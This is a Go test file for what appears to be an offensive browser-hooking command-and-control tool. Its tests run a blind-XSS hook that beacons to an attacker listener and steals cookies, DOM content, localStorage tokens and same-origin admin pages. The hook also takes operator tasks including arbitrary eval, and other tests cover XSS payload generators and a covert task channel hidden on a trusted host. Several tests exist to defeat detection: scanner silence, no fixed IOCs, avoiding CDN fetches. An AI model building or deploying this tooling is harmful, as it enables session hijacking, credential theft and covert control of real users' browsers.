package browserhook

// The hook is the one part of this package that does not run in Go, so it is the
// part most likely to be wrong in a way no Go test would notice. These tests
// therefore execute the SHIPPED payload — fetched from the listener's own hook
// endpoint, the way a victim page fetches it — in node against the real listener,
// and assert the loot that comes back.
//
// node provides everything the hook needs natively: WebCrypto (crypto.subtle) for
// the AES-GCM sealing, fetch, btoa/atob and TextEncoder. Only the DOM is stubbed.
//
// HONEST LIMIT: node is not a browser. It does not enforce CORS, has no cookie
// jar, and has no Same-Origin Policy — so what is verified here is the hook's own
// logic and the wire protocol, NOT the browser behaviour the technique ultimately
// depends on (credentials:"include" attaching a session cookie, an opaque no-cors
// response, a CSP refusal). Those are called out as unverified in the E2E log.

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"
)

// hookedSession returns a SNAPSHOT of the first hooked browser for field
// assertions, and the LIVE session for polling. Both are needed because
// Sessions() deliberately hands out snapshots (see SessionView): a wait loop
// over a snapshot would poll a frozen copy forever.
func hookedSession(t *testing.T, l *Listener) (SessionView, *Session) {
	t.Helper()
	vs := l.Sessions()
	if len(vs) == 0 {
		t.Fatal("no hooked session")
	}
	live, err := l.Session(vs[0].ID)
	if err != nil {
		t.Fatalf("live session for %s: %v", vs[0].ID, err)
	}
	return vs[0], live
}

const testPSK = "hook-test-psk-0123456789"

func TestSealerRoundTripAndRejection(t *testing.T) {
	s, err := NewSealer(testPSK)
	if err != nil {
		t.Fatal(err)
	}
	tok, err := s.Seal([]byte(`{"hello":"world"}`))
	if err != nil {
		t.Fatal(err)
	}
	got, err := s.Open(tok)
	if err != nil || string(got) != `{"hello":"world"}` {
		t.Fatalf("round trip failed: %q %v", got, err)
	}

	// A different PSK must not open it, and must say why rather than returning
	// partial plaintext — this data drives the operator's console.
	other, _ := NewSealer("a different psk entirely")
	if _, err := other.Open(tok); err == nil {
		t.Error("a foreign PSK opened the token")
	} else if !strings.Contains(err.Error(), "decryption failed") {
		t.Errorf("unhelpful error for a foreign token: %v", err)
	}

	// Tampering must fail: GCM is authenticated, and a flipped byte in the console
	// would be worse than a dropped message.
	bad := []byte(tok)
	bad[len(bad)-6] ^= 0x01
	if _, err := s.Open(string(bad)); err == nil {
		t.Error("a tampered token was accepted")
	}

	// No PSK, no channel: an unsealed hook would put cookies and DOM in cleartext.
	if _, err := NewSealer(""); err != ErrNoPSK {
		t.Errorf("an empty PSK produced %v, want ErrNoPSK", err)
	}

	// The derived key must be stable for a PSK (the hook bakes it) and differ
	// between PSKs (channels must not be substitutable).
	s2, _ := NewSealer(testPSK)
	if s.KeyHex() != s2.KeyHex() {
		t.Error("the derived key is not stable for a PSK")
	}
	if s.KeyHex() == other.KeyHex() {
		t.Error("two PSKs derived the same channel key")
	}
}

// The endpoint paths must be PSK-derived with no constant anywhere: a fixed path
// is a cross-deployment IOC, which is the reason pkg/lots refuses a static marker.
func TestPathsAreDerivedAndCarryNoConstant(t *testing.T) {
	a, b := PathsFor(testPSK), PathsFor("another psk")
	if a.Hook == b.Hook || a.Beacon == b.Beacon {
		t.Error("two PSKs produced the same endpoint path")
	}
	if a.Hook == a.Beacon {
		t.Error("the hook and beacon paths are identical")
	}
	if PathsFor(testPSK).Hook != a.Hook {
		t.Error("paths are not stable for a PSK")
	}
	for _, p := range []string{a.Hook, a.Beacon} {
		for _, bad := range []string{"hook", "beacon", "rd", "racc"} {
			if strings.Contains(strings.ToLower(p), bad) {
				t.Errorf("path %q leaks the literal %q", p, bad)
			}
		}
	}
}

// The listener faces the internet. It must serve the two hook endpoints and
// nothing else — in particular nothing from the operator console, which lives on
// a separate loopback mux with signed commands and an encrypted store.
func TestListenerServesOnlyHookEndpoints(t *testing.T) {
	l, err := NewListener(testPSK, Options{BeaconURL: "http://x/beacon"})
	if err != nil {
		t.Fatal(err)
	}
	l.hookJS = "// payload"
	srv := httptest.NewServer(l.Mux())
	defer srv.Close()

	// The two that must exist.
	for _, path := range []string{l.Paths().Hook} {
		r, err := http.Get(srv.URL + path)
		if err != nil {
			t.Fatal(err)
		}
		r.Body.Close()
		if r.StatusCode != 200 {
			t.Errorf("%s returned %d, want 200", path, r.StatusCode)
		}
	}

	// Everything else must not. "/" especially: a listener that serves an index
	// tells a scanner it found something.
	for _, path := range []string{
		"/", "/index.html", "/operator/", "/api/exec", "/graph", "/tlsview/",
		"/hook.js", "/beacon", "/favicon.ico", "/.env",
	} {
		r, err := http.Get(srv.URL + path)
		if err != nil {
			t.Fatal(err)
		}
		body, _ := readAllLimited(r)
		r.Body.Close()
		if r.StatusCode == 200 {
			t.Errorf("%s returned 200 (%d bytes) — this listener is victim-facing and must expose nothing else",
				path, len(body))
		}
	}
}

func readAllLimited(r *http.Response) ([]byte, error) {
	buf := make([]byte, 4096)
	n, _ := r.Body.Read(buf)
	return buf[:n], nil
}

// A scanner must learn nothing from the beacon: every malformed, foreign or
// wrong-method request answers 204 with no body.
func TestBeaconIsSilentToAnythingItDoesNotUnderstand(t *testing.T) {
	l, _ := NewListener(testPSK, Options{BeaconURL: "http://x/b"})
	l.hookJS = "//"
	srv := httptest.NewServer(l.Mux())
	defer srv.Close()
	beacon := srv.URL + l.Paths().Beacon

	cases := []struct{ name, method, body string }{
		{"GET", "GET", ""},
		{"OPTIONS preflight", "OPTIONS", ""},
		{"empty POST", "POST", ""},
		{"garbage POST", "POST", "not base64 at all !!!"},
		{"valid base64, wrong key", "POST", "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"},
	}
	for _, c := range cases {
		req, _ := http.NewRequest(c.method, beacon, strings.NewReader(c.body))
		r, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatalf("%s: %v", c.name, err)
		}
		body, _ := readAllLimited(r)
		r.Body.Close()
		if r.StatusCode != http.StatusNoContent {
			t.Errorf("%s returned %d, want 204", c.name, r.StatusCode)
		}
		if len(body) != 0 {
			t.Errorf("%s returned a body (%q) — a scanner should learn nothing", c.name, body)
		}
	}
}

func TestHookJSRefusesAnUnusableConfiguration(t *testing.T) {
	cases := map[string]Options{
		"no key":                {BeaconURL: "http://x/b"},
		"no beacon":             {KeyHex: "ab"},
		"lots without task url": {KeyHex: "ab", BeaconURL: "http://x/b", Transport: TransportLoTS, MarkerOpen: "[a]", MarkerClose: "[/a]"},
		"lots without markers":  {KeyHex: "ab", BeaconURL: "http://x/b", Transport: TransportLoTS, TaskURL: "http://y/t"},
		"unknown transport":     {KeyHex: "ab", BeaconURL: "http://x/b", Transport: Transport("ws")},
	}
	for name, o := range cases {
		if _, err := HookJS(o); err == nil {
			t.Errorf("%s produced a hook instead of an error — it would silently do nothing in the victim's page", name)
		}
	}
}

// ── the end-to-end: the shipped payload, in node, against the real listener ──

func nodeOrSkip(t *testing.T) string {
	t.Helper()
	n, err := exec.LookPath("node")
	if err != nil {
		t.Skip("node not on PATH")
	}
	return n
}

// domStub is the minimum a page provides. navigator is defined with
// defineProperty because node ships it read-only and a plain assignment is
// silently ignored.
const domStub = `
const __loc = { origin: ORIGIN, href: HREF };
globalThis.window = globalThis;
globalThis.location = __loc;
Object.defineProperty(globalThis, 'navigator', { value: { userAgent: 'HookTest/1.0' }, configurable: true });
const __store = () => { const m = new Map(); return {
  get length() { return m.size; },
  key: i => [...m.keys()][i], getItem: k => m.get(k) ?? null,
  setItem: (k, v) => m.set(k, String(v)), removeItem: k => m.delete(k) }; };
globalThis.localStorage = __store();
globalThis.sessionStorage = __store();
globalThis.localStorage.setItem('access_token', 'eyJhbGciOi.FAKE.TOKEN');
globalThis.document = {
  cookie: 'sid=abc123; theme=dark',
  title: 'Support Desk — Ticket #4711',
  referrer: 'https://intranet.example/queue',
  documentElement: { outerHTML: '<html><body><h1>Ticket #4711</h1><div id="vault">secret-marker-9f3</div></body></html>' },
  querySelector: sel => sel === '#vault'
    ? { outerHTML: '<div id="vault">secret-marker-9f3</div>' } : null,
  createElement: () => ({ style: {} }),
  body: { appendChild() {} },
};
globalThis.addEventListener = () => {};
`

func runHookInNode(t *testing.T, hookURL, origin, href string, seconds int) (*exec.Cmd, func()) {
	t.Helper()
	node := nodeOrSkip(t)
	script := strings.NewReplacer("ORIGIN", fmt.Sprintf("%q", origin), "HREF", fmt.Sprintf("%q", href)).
		Replace(domStub) + `
(async () => {
  const src = await (await fetch(` + fmt.Sprintf("%q", hookURL) + `)).text();
  new Function(src)();
  setTimeout(() => process.exit(0), ` + fmt.Sprint(seconds*1000) + `);
})();
`
	f := filepath.Join(t.TempDir(), "hook.js")
	if err := os.WriteFile(f, []byte(script), 0o600); err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(node, f)
	cmd.Stderr = os.Stderr
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	return cmd, func() { _ = cmd.Process.Kill(); _, _ = cmd.Process.Wait() }
}

func waitFor(t *testing.T, what string, d time.Duration, cond func() bool) {
	t.Helper()
	deadline := time.Now().Add(d)
	for time.Now().Before(deadline) {
		if cond() {
			return
		}
		time.Sleep(50 * time.Millisecond)
	}
	t.Fatalf("timed out waiting for %s", what)
}

func TestHookEndToEndXHR(t *testing.T) {
	nodeOrSkip(t)

	l, err := NewListener(testPSK, Options{IntervalMS: 300, JitterPct: 10})
	if err != nil {
		t.Fatal(err)
	}
	srv := httptest.NewServer(l.Mux())
	defer srv.Close()
	// Build the payload against the live server address, exactly as Start does.
	l.opts.BeaconURL = srv.URL + l.Paths().Beacon
	js, err := HookJS(l.opts)
	if err != nil {
		t.Fatal(err)
	}
	l.hookJS = js

	const origin = "https://support.example"
	_, stop := runHookInNode(t, srv.URL+l.Paths().Hook, origin, origin+"/tickets/4711", 25)
	defer stop()

	// 1. It hooks: the first beacon registers a session with its own fingerprint.
	waitFor(t, "the browser to hook", 10*time.Second, func() bool { return len(l.Sessions()) > 0 })
	view, sess := hookedSession(t, l)
	if view.Origin != origin {
		t.Errorf("origin = %q, want %q", view.Origin, origin)
	}
	if view.UserAgent != "HookTest/1.0" {
		t.Errorf("user agent = %q", view.UserAgent)
	}
	if view.RemoteIP == "" {
		t.Error("no remote IP recorded")
	}

	// 2. It takes a task and returns the blind-XSS loot.
	if _, err := l.Task(sess.ID, "capture", ""); err != nil {
		t.Fatal(err)
	}
	waitFor(t, "capture loot", 10*time.Second, func() bool {
		for _, r := range sess.Results() {
			if r.Module == "capture" {
				return true
			}
		}
		return false
	})
	var cap struct {
		Origin, URL, Referrer, Title, Cookies, DOM string
		CookieNote                                 string `json:"cookieNote"`
		DOMBytes                                   int    `json:"domBytes"`
	}
	found := false
	for _, r := range sess.Results() {
		if r.Module != "capture" {
			continue
		}
		if r.Err != "" {
			t.Fatalf("capture failed in the page: %s", r.Err)
		}
		if err := json.Unmarshal(r.Data, &cap); err != nil {
			t.Fatalf("capture payload is not the documented shape: %v", err)
		}
		found = true
	}
	if !found {
		t.Fatal("no capture result")
	}
	if cap.Origin != origin || !strings.Contains(cap.URL, "/tickets/4711") {
		t.Errorf("capture lost its location: %+v", cap)
	}
	if !strings.Contains(cap.Cookies, "sid=abc123") {
		t.Errorf("JS-readable cookies missing: %q", cap.Cookies)
	}
	if !strings.Contains(cap.CookieNote, "HttpOnly") {
		t.Error("the capture does not carry its own HttpOnly caveat — the operator would read the cookie list as complete")
	}
	if !strings.Contains(cap.DOM, "secret-marker-9f3") || cap.DOMBytes == 0 {
		t.Errorf("DOM not captured: %d bytes", cap.DOMBytes)
	}
	if !strings.Contains(cap.Referrer, "intranet.example") {
		t.Errorf("referrer lost: %q — for a blind XSS that is half the answer", cap.Referrer)
	}

	// 3. Targeted modules.
	for _, tc := range []struct {
		module, arg, want string
	}{
		{"dom", "#vault", "secret-marker-9f3"},
		{"storage", "", "FAKE.TOKEN"},
		{"eval", "1+1", "2"},
	} {
		if _, err := l.Task(sess.ID, tc.module, tc.arg); err != nil {
			t.Fatal(err)
		}
		waitFor(t, tc.module+" result", 10*time.Second, func() bool {
			for _, r := range sess.Results() {
				if r.Module == tc.module {
					return true
				}
			}
			return false
		})
		for _, r := range sess.Results() {
			if r.Module != tc.module {
				continue
			}
			if r.Err != "" {
				t.Errorf("%s failed in the page: %s", tc.module, r.Err)
				continue
			}
			if !strings.Contains(string(r.Data), tc.want) {
				t.Errorf("%s returned %s, want it to contain %q", tc.module, r.Data, tc.want)
			}
		}
	}

	// 4. A module failure must come back as a finding, not vanish. The hook has no
	//    "nope" module, so the listener's own guard is checked separately; here a
	//    selector that matches nothing must surface its error.
	if _, err := l.Task(sess.ID, "dom", "#does-not-exist"); err != nil {
		t.Fatal(err)
	}
	waitFor(t, "a reported module failure", 10*time.Second, func() bool {
		for _, r := range sess.Results() {
			if r.Module == "dom" && r.Err != "" {
				return true
			}
		}
		return false
	})

	// 5. An unknown module is refused at the operator's end, so they find out now
	//    rather than after a beacon interval.
	if _, err := l.Task(sess.ID, "not-a-module", ""); err == nil {
		t.Error("an unknown module was queued")
	}
}

// mirror is the capability that matters most, so its two outcomes are both pinned:
// a same-origin fetch comes back with status, headers and body; a cross-origin one
// is refused with an explanation instead of an empty result.
func TestHookMirrorRidesTheOriginAndRefusesCrossOrigin(t *testing.T) {
	nodeOrSkip(t)

	// The "victim application": a page only its own origin should reach.
	app := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/admin/vault" {
			w.Header().Set("X-Frame-Options", "DENY")
			w.Write([]byte("<h1>Credential Vault</h1><code>svc_backup:Winter2026!</code>"))
			return
		}
		http.NotFound(w, r)
	}))
	defer app.Close()
	elsewhere := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.Write([]byte("other origin"))
	}))
	defer elsewhere.Close()

	l, _ := NewListener(testPSK, Options{IntervalMS: 300, JitterPct: 10})
	srv := httptest.NewServer(l.Mux())
	defer srv.Close()
	l.opts.BeaconURL = srv.URL + l.Paths().Beacon
	l.hookJS, _ = HookJS(l.opts)

	_, stop := runHookInNode(t, srv.URL+l.Paths().Hook, app.URL, app.URL+"/queue", 25)
	defer stop()
	waitFor(t, "the browser to hook", 10*time.Second, func() bool { return len(l.Sessions()) > 0 })
	_, sess := hookedSession(t, l)

	// Same origin: the operator reaches the page through the victim.
	l.Task(sess.ID, "mirror", "/admin/vault")
	waitFor(t, "mirror result", 10*time.Second, func() bool {
		for _, r := range sess.Results() {
			if r.Module == "mirror" {
				return true
			}
		}
		return false
	})
	var got struct {
		URL     string            `json:"url"`
		Status  int               `json:"status"`
		Headers map[string]string `json:"headers"`
		Body    string            `json:"body"`
		Bytes   int               `json:"bytes"`
	}
	for _, r := range sess.Results() {
		if r.Module != "mirror" {
			continue
		}
		if r.Err != "" {
			t.Fatalf("mirror failed: %s", r.Err)
		}
		if err := json.Unmarshal(r.Data, &got); err != nil {
			t.Fatal(err)
		}
	}
	if got.Status != 200 || !strings.Contains(got.Body, "svc_backup:Winter2026!") {
		t.Errorf("mirror did not return the page: status=%d bytes=%d", got.Status, got.Bytes)
	}
	if got.Headers["x-frame-options"] == "" {
		t.Errorf("mirror dropped the response headers: %v", got.Headers)
	}

	// Cross origin: the Same-Origin Policy is the boundary, and saying so is the
	// point — an empty result would read like "the page was blank".
	l.Task(sess.ID, "mirror", elsewhere.URL+"/")
	waitFor(t, "the cross-origin refusal", 10*time.Second, func() bool {
		for _, r := range sess.Results() {
			if r.Module == "mirror" && r.Err != "" {
				return true
			}
		}
		return false
	})
	var sawSOP bool
	for _, r := range sess.Results() {
		if r.Module == "mirror" && strings.Contains(r.Err, "Same-Origin Policy") {
			sawSOP = true
		}
	}
	if !sawSOP {
		t.Error("the cross-origin refusal does not name the Same-Origin Policy")
	}
}

// The LoTS split: tasking is READ from a trusted host that sends CORS, results go
// out on the no-CORS path. Duplicates are expected there, because the hook cannot
// see its own response — so suppression is part of the contract, not a nicety.
func TestHookLoTSTransportReadsTasksFromATrustedHost(t *testing.T) {
	nodeOrSkip(t)

	l, _ := NewListener(testPSK, Options{IntervalMS: 300, JitterPct: 10, Transport: TransportLoTS})
	srv := httptest.NewServer(l.Mux())
	defer srv.Close()

	// The "trusted host": a static file with the sealed blob bracketed by the
	// PSK-derived markers, among ordinary-looking content.
	var blob struct {
		mu   sync.Mutex
		text string
	}
	trusted := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		blob.mu.Lock()
		body := "# Changelog\n\n- fixed a thing\n" + blob.text + "\n- shipped\n"
		blob.mu.Unlock()
		w.Header().Set("Access-Control-Allow-Origin", "*")
		w.Write([]byte(body))
	}))
	defer trusted.Close()

	l.opts.BeaconURL = srv.URL + l.Paths().Beacon
	l.opts.TaskURL = trusted.URL + "/CHANGELOG.md"
	l.hookJS, _ = HookJS(l.opts)

	const origin = "https://app.example"
	_, stop := runHookInNode(t, srv.URL+l.Paths().Hook, origin, origin+"/dash", 25)
	defer stop()

	waitFor(t, "the browser to hook over the lots transport", 10*time.Second,
		func() bool { return len(l.Sessions()) > 0 })
	_, sess := hookedSession(t, l)

	// Queue, then publish the blob the way the operator would.
	tk, err := l.Task(sess.ID, "capture", "")
	if err != nil {
		t.Fatal(err)
	}
	b, err := l.TaskBlob(sess.ID)
	if err != nil {
		t.Fatal(err)
	}
	if b == "" {
		t.Fatal("TaskBlob returned nothing with a task queued")
	}
	if !strings.HasPrefix(b, l.opts.MarkerOpen) || !strings.HasSuffix(b, l.opts.MarkerClose) {
		t.Errorf("the blob is not marker-bracketed: %.40s…", b)
	}
	blob.mu.Lock()
	blob.text = b
	blob.mu.Unlock()

	waitFor(t, "loot over the lots split", 15*time.Second, func() bool {
		for _, r := range sess.Results() {
			if r.Module == "capture" {
				return true
			}
		}
		return false
	})

	// The blob stays published, so the hook keeps seeing the same task. It must run
	// it ONCE: the hook de-duplicates by task id, and the listener drops replayed
	// sequence numbers. Without both, a published task would loop forever.
	time.Sleep(2 * time.Second)
	n := 0
	for _, r := range sess.Results() {
		if r.TaskID == tk.ID {
			n++
		}
	}
	if n != 1 {
		t.Errorf("the task published on the trusted host (%s) ran %d times, want exactly 1 — "+
			"the blob is still there, so de-duplication is what stops a loop", tk.ID, n)
	}
	// And the auto-capture must be distinguishable from it, or an operator cannot tell
	// which result answered which question.
	auto := 0
	for _, r := range sess.Results() {
		if r.Module == "capture" && r.TaskID != tk.ID {
			auto++
		}
	}
	if auto != 1 {
		t.Errorf("expected exactly one auto-capture alongside the tasked one, got %d", auto)
	}
}

// TaskBlob must be empty when nothing is queued, so the operator does not publish
// an empty marker pair on a trusted host for no reason.
func TestTaskBlobIsEmptyWithoutTasks(t *testing.T) {
	l, _ := NewListener(testPSK, Options{BeaconURL: "http://x/b"})
	l.mu.Lock()
	l.sessions["abcdef1234"] = &Session{ID: "abcdef1234", LastSeen: time.Now()}
	l.mu.Unlock()
	b, err := l.TaskBlob("abcdef")
	if err != nil {
		t.Fatal(err)
	}
	if b != "" {
		t.Errorf("TaskBlob returned %q with nothing queued", b)
	}
}

func TestSessionResolutionMatchesThePeerConvention(t *testing.T) {
	l, _ := NewListener(testPSK, Options{BeaconURL: "http://x/b"})
	l.mu.Lock()
	l.sessions["aa11bb22"] = &Session{ID: "aa11bb22"}
	l.sessions["aa99cc33"] = &Session{ID: "aa99cc33"}
	l.mu.Unlock()

	if _, err := l.Session("aa11"); err != nil {
		t.Errorf("a unique prefix did not resolve: %v", err)
	}
	if _, err := l.Session("aa"); err == nil {
		t.Error("an ambiguous prefix resolved")
	} else if !strings.Contains(err.Error(), "be more specific") {
		t.Errorf("unhelpful ambiguity error: %v", err)
	}
	if _, err := l.Session("zz"); err == nil {
		t.Error("an unknown prefix resolved")
	}
}

func TestXSSPayloadsCarryTheHookURLInEveryContext(t *testing.T) {
	const u = "https://cdn.example/x.js"
	ps := XSSPayloads(u)
	if len(ps) < 8 {
		t.Fatalf("only %d payload contexts", len(ps))
	}
	for _, p := range ps {
		if !strings.Contains(p.Payload, u) {
			t.Errorf("%s does not carry the hook URL: %s", p.Context, p.Payload)
		}
		if p.Context == "" {
			t.Error("a payload has no context label — the operator needs to know where it fits")
		}
	}
}

func TestRestGapsAndModulesStayHonest(t *testing.T) {
	gaps := strings.Join(RestGaps(), "\n")
	for _, want := range []string{"HttpOnly", "Same-Origin", "baked into the hook payload", "no-cors", "CSP", "dies with the tab"} {
		if !strings.Contains(gaps, want) {
			t.Errorf("the rest-gaps no longer mention %q", want)
		}
	}
	// Every module must carry its limit: a capability list without limits is the
	// thing this repo's honesty contract exists to prevent.
	for _, m := range Modules() {
		if m.Desc == "" || m.Limit == "" {
			t.Errorf("module %q is missing a description or its honest limit", m.Name)
		}
	}
	// And the screenshot module must stay absent, with the reason recorded.
	for _, m := range Modules() {
		if strings.Contains(strings.ToLower(m.Name), "screen") || strings.Contains(strings.ToLower(m.Name), "shot") {
			t.Errorf("a screenshot module appeared (%q) — the usual implementation pulls html2canvas "+
				"from a public CDN, which is an IOC from the compromised page", m.Name)
		}
	}
	if !strings.Contains(gaps, "html2canvas") {
		t.Error("the rest-gaps no longer explain why there is no screenshot module")
	}
}

// An ephemeral listen port must not end up in the payload's callback URL. The hook
// would be served correctly and never call back — the quietest possible failure,
// and the one a lab test with a fixed port would never surface.
func TestEphemeralPortIsResolvedIntoTheCallbackURL(t *testing.T) {
	l, err := NewListener(testPSK, Options{IntervalMS: 1000})
	if err != nil {
		t.Fatal(err)
	}
	if err := l.Start("127.0.0.1:0", "http://127.0.0.1:0"); err != nil {
		t.Fatal(err)
	}
	defer l.Stop(context.Background())

	if strings.Contains(l.HookJS(), ":0/") {
		t.Errorf("the payload calls back to port 0:\n%s", firstLineContaining(l.HookJS(), "BEACON="))
	}
	if !strings.Contains(l.HookJS(), l.Addr()) {
		t.Errorf("the payload does not carry the bound address %s", l.Addr())
	}

	// An explicit base (a redirector in front) must be left alone.
	l2, _ := NewListener(testPSK, Options{})
	if err := l2.Start("127.0.0.1:0", "https://cdn.example"); err != nil {
		t.Fatal(err)
	}
	defer l2.Stop(context.Background())
	if !strings.Contains(l2.HookJS(), "https://cdn.example") {
		t.Error("an explicit base URL was rewritten")
	}
}

func firstLineContaining(s, needle string) string {
	for _, l := range strings.Split(s, "\n") {
		if strings.Contains(l, needle) {
			return l
		}
	}
	return ""
}

// insecureDOMStub is domStub with crypto.subtle removed, which is what a plain
// http:// page looks like: crypto.getRandomValues is still there (it is not
// secure-context-gated) but crypto.subtle is undefined (MDN).
const insecureDOMStub = `
const __rc = globalThis.crypto;
Object.defineProperty(globalThis, 'crypto', {
  value: { getRandomValues: __rc.getRandomValues.bind(__rc) }, configurable: true });
` + domStub

// The capability this fallback exists for. Before it, a hook on an insecure origin
// threw on its first seal, the loop swallowed the error and it made ZERO requests
// forever — measured, not assumed. A great many internal applications are plain
// http://, so that was a silent hole in the technique.
func TestHookWorksOnAnInsecureOriginWithoutWebCrypto(t *testing.T) {
	nodeOrSkip(t)

	l, err := NewListener(testPSK, Options{IntervalMS: 300, JitterPct: 10})
	if err != nil {
		t.Fatal(err)
	}
	srv := httptest.NewServer(l.Mux())
	defer srv.Close()
	l.opts.BeaconURL = srv.URL + l.Paths().Beacon
	l.hookJS, err = HookJS(l.opts)
	if err != nil {
		t.Fatal(err)
	}

	const origin = "http://intranet.local" // note: http, not https
	node := nodeOrSkip(t)
	script := strings.NewReplacer("ORIGIN", fmt.Sprintf("%q", origin), "HREF", fmt.Sprintf("%q", origin+"/app")).
		Replace(insecureDOMStub) + `
(async () => {
  if (globalThis.crypto.subtle) { console.error("stub failed: subtle is still present"); process.exit(1); }
  const src = await (await fetch(` + fmt.Sprintf("%q", srv.URL+l.Paths().Hook) + `)).text();
  new Function(src)();
  setTimeout(() => process.exit(0), 25000);
})();
`
	f := filepath.Join(t.TempDir(), "insecure.js")
	if err := os.WriteFile(f, []byte(script), 0o600); err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(node, f)
	cmd.Stderr = os.Stderr
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { _ = cmd.Process.Kill(); _, _ = cmd.Process.Wait() }()

	waitFor(t, "a hook from an insecure origin", 15*time.Second, func() bool { return len(l.Sessions()) > 0 })
	view, sess := hookedSession(t, l)
	if view.Origin != origin {
		t.Errorf("origin = %q, want %q", view.Origin, origin)
	}

	// It must have declared the fallback suite, and the listener must have recorded
	// it — otherwise the reply would be sealed with AES-GCM the page cannot open.
	if got := sess.suiteOf(); got != SuiteChaCha20Poly1305 {
		t.Fatalf("session suite = %s, want %s — the listener would answer with a cipher "+
			"this page cannot open, producing a silent one-way channel", got, SuiteChaCha20Poly1305)
	}

	// And tasking must actually work in both directions, which is the whole point.
	if _, err := l.Task(sess.ID, "capture", ""); err != nil {
		t.Fatal(err)
	}
	waitFor(t, "loot over the ChaCha20-Poly1305 fallback", 15*time.Second, func() bool {
		for _, r := range sess.Results() {
			if r.Module == "capture" && r.Err == "" {
				return true
			}
		}
		return false
	})
	for _, r := range sess.Results() {
		if r.Module == "capture" {
			if !strings.Contains(string(r.Data), "secret-marker-9f3") {
				t.Errorf("capture over the fallback returned %.120s…", r.Data)
			}
		}
	}
}

// A secure-context hook must still choose AES-GCM, so the fallback is a fallback and
// not a silent downgrade for everyone.
func TestSecureContextStillUsesWebCrypto(t *testing.T) {
	nodeOrSkip(t)
	l, _ := NewListener(testPSK, Options{IntervalMS: 300, JitterPct: 10})
	srv := httptest.NewServer(l.Mux())
	defer srv.Close()
	l.opts.BeaconURL = srv.URL + l.Paths().Beacon
	l.hookJS, _ = HookJS(l.opts)

	_, stop := runHookInNode(t, srv.URL+l.Paths().Hook, "https://secure.test", "https://secure.test/x", 20)
	defer stop()
	waitFor(t, "the browser to hook", 10*time.Second, func() bool { return len(l.Sessions()) > 0 })
	if _, live := hookedSession(t, l); live.suiteOf() != SuiteAESGCM {
		t.Errorf("a secure context negotiated %s, want %s — the fallback must not be a blanket downgrade",
			live.suiteOf(), SuiteAESGCM)
	}
}

// The beacon response must carry CORS. Without it a cross-origin fetch still SENDS
// (so the session registers and the task queue drains) but the page cannot read the
// reply — the hook never sees a task and never returns a result, and the operator
// sees a browser that is alive with "0 queued · 0 result(s)" forever.
//
// node does not enforce CORS, so every node test here passed with the header missing.
// A real Chromium found it in one run. This test is the cheap guard that keeps it.
func TestBeaconResponseCarriesCORS(t *testing.T) {
	l, err := NewListener(testPSK, Options{BeaconURL: "http://x/b"})
	if err != nil {
		t.Fatal(err)
	}
	l.hookJS = "//"
	srv := httptest.NewServer(l.Mux())
	defer srv.Close()

	// Both the task-carrying path and every silent-rejection path: a hook whose
	// beacon is rejected must still be able to see the rejection.
	env, _ := l.sealer.SealJSON(map[string]any{"id": "abcdef0123456789", "origin": "https://x.test", "seq": 1})
	for _, c := range []struct{ name, body string }{
		{"valid envelope", env},
		{"garbage", "not-sealed-at-all"},
		{"empty", ""},
	} {
		req, _ := http.NewRequest("POST", srv.URL+l.Paths().Beacon, strings.NewReader(c.body))
		req.Header.Set("Content-Type", "text/plain;charset=UTF-8")
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatalf("%s: %v", c.name, err)
		}
		got := resp.Header.Get("Access-Control-Allow-Origin")
		resp.Body.Close()
		if got != "*" {
			t.Errorf("%s: beacon response has Access-Control-Allow-Origin %q — a cross-origin "+
				"page cannot read the reply, so the hook would never receive a task", c.name, got)
		}
	}

	// And the hook path, for a fetch()-based loader.
	resp, err := http.Get(srv.URL + l.Paths().Hook)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.Header.Get("Access-Control-Allow-Origin") != "*" {
		t.Error("the hook payload has no CORS header; a fetch()-based loader would fail")
	}
}
